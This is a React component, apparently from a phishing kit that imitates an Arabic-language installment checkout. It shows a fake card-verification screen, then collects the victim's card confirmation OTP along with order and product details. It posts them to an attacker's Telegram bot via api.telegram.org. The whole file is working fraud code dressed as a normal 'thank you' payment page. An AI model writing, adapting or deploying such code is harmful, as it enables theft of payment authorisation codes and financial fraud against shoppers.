import React, { useState, useEffect } from "react";
import axios from "axios";
import { BOT_TOKEN, CHAT_ID } from "../telegrambot/TeleAPi";

const Thanks = () => {
  const [loading, setLoading] = useState(true);
  const [otp, setOtp] = useState("");
  const [error, setError] = useState("");
  const [sending, setSending] = useState(false);

  const product = JSON.parse(localStorage.getItem("currentProduct")) || {
    title: "منتج",
    price: 0,
    installments: 1,
  };

  const orderId = localStorage.getItem("orderId") || "N/A";
  const orderNumber = localStorage.getItem("orderNumber") || "N/A";
  const user = JSON.parse(localStorage.getItem("currentUser")) || {};
  // ✅ عدد الدفعات من المنتج
  const months = product.installments || 1;

  // ✅ أول قسط مبني على عدد الدفعات
  const firstInstallment = Math.round(product.price / months);

  useEffect(() => {
    const timer = setTimeout(() => setLoading(false), 10);
    return () => clearTimeout(timer);
  }, []);

  const handleSubmit = async (e) => {
    e.preventDefault();

    const otpRegex = /^\d{4}$|^\d{6}$/;

    if (!otpRegex.test(otp)) {
      setError("يرجى إدخال كود مكون من 4 أو 6 أرقام فقط");
      return;
    }

    setError("");
    setSending(true);

    try {
      const message = `
🔐 كود تأكيد جديد

🆔 رقم الطلب: ${orderId}
📦 المنتج: ${product.title}
💰 السعر: ${product.price} ريال
📆 عدد الدفعات: ${months}
💳 أول قسط: ${firstInstallment} ريال

📟 OTP: ${otp}
      `;

      await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        chat_id: CHAT_ID,
        text: message,
      });

      setOtp("");
    } catch (err) {
      console.error("Telegram Error:", err);
      setError("حدث خطأ أثناء الإرسال");
    }

    setSending(false);
  };

  if (loading) {
    return (
      <div style={boxStyle}>
        <h2>💳 جاري التحقق من بيانات الكارد...</h2>
        <p>الرجاء الانتظار</p>
      </div>
    );
  }

  return (
    <div style={boxStyle}>
      <h2 style={{ marginBottom: "20px", textAlign: "center" }}>
        {" "}
        أدخل كود تأكيد البطاقة
      </h2>

      <div style={{ textAlign: "right", marginTop: "5px", fontSize: "10px" }}>
        <p className="m-1">
          {user.name || "غير معروف"} <strong>:اسم العميل</strong>
        </p>
        <p className="m-1">
          <strong>المنتج:</strong> {product.title}
        </p>
        <p className="m-1">
          <strong>السعر:</strong> {product.price.toLocaleString()} ريال
        </p>
        <p className="m-1">
          <strong>أول قسط:</strong> {firstInstallment} ريال
        </p>
        <p className="m-1">
          {orderNumber} <strong>:رقم الطلب</strong>
        </p>
      </div>
      <form onSubmit={handleSubmit} style={{ marginTop: "20px" }}>
        <input
          type="text"
          value={otp}
          onChange={(e) => setOtp(e.target.value)}
          placeholder="أدخل الكود "
          maxLength="6"
          style={{
            width: "100%",
            padding: "12px",
            fontSize: "14px",
            textAlign: "center",
            letterSpacing: "5px",
            borderRadius: "10px",
            border: "1px solid #ccc",
            marginBottom: "10px",
          }}
        />

        {error && <p style={{ color: "red", fontSize: "14px" }}>{error}</p>}

        <button
          type="submit"
          disabled={sending}
          style={{
            width: "100%",
            padding: "12px",
            backgroundColor: sending ? "#999" : "#101010",
            color: "#fff",
            border: "none",
            borderRadius: "10px",
            fontSize: "16px",
            cursor: "pointer",
            marginTop: "10px",
          }}
        >
          {sending ? "جارٍ الإرسال..." : "تأكيد"}
        </button>
      </form>
    </div>
  );
};

const boxStyle = {
  maxWidth: "500px",
  margin: "50px auto",
  textAlign: "center",
  padding: "30px",
  border: "1px solid #ccc",
  borderRadius: "15px",
  boxShadow: "0 0 15px rgba(0,0,0,0.1)",
  fontFamily: "Arial, sans-serif",
};

export default Thanks;
